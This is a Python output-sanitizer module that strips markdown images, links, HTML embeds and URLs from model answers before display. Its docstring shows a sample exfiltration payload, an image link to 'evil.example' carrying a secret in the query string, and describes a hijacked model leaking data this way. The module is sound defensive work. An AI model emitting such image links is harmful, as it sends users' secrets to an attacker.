"""Output hygiene: an answer shown to a person must not carry data out through links or images.

A hijacked model can write ``![x](https://evil.example/p.png?d=<secret>)``; the client renders the image and the
secret leaves with the request (the exfiltration channel of the "lethal trifecta"). The network's own documents
contain no links, so the default policy removes every URL, markdown image, markdown link target and HTML
embed from model output, keeping the visible label. It runs in backend code after the model, before display.
"""

from __future__ import annotations

import re

_MD_IMG = re.compile(r"!\[([^\]]*)\]\([^)]*\)")
_MD_LINK = re.compile(r"\[([^\]]*)\]\((?:https?:|//|www\.)[^)]*\)", re.I)
_HTML = re.compile(r"<\s*/?\s*(?:img|iframe|script|a|link|object|embed|svg|style)\b[^>]*>", re.I)
_URL = re.compile(r"(?:https?://|www\.)[^\s)>\]\"']+", re.I)


def sanitize_output(text: str) -> tuple[str, list[str]]:
    """Return (clean text, findings). Findings name the kinds of construct that were removed."""
    found: list[str] = []

    def sub(rx: re.Pattern, repl, kind: str, s: str) -> str:
        new, n = rx.subn(repl, s)
        if n:
            found.append(kind)
        return new

    s = sub(_MD_IMG, lambda m: f"[image removed{': ' + m.group(1) if m.group(1) else ''}]", "markdown_image", text)
    s = sub(_MD_LINK, lambda m: m.group(1), "markdown_link", s)
    s = sub(_HTML, "", "html_embed", s)
    s = sub(_URL, "[link removed]", "bare_url", s)
    return s, found
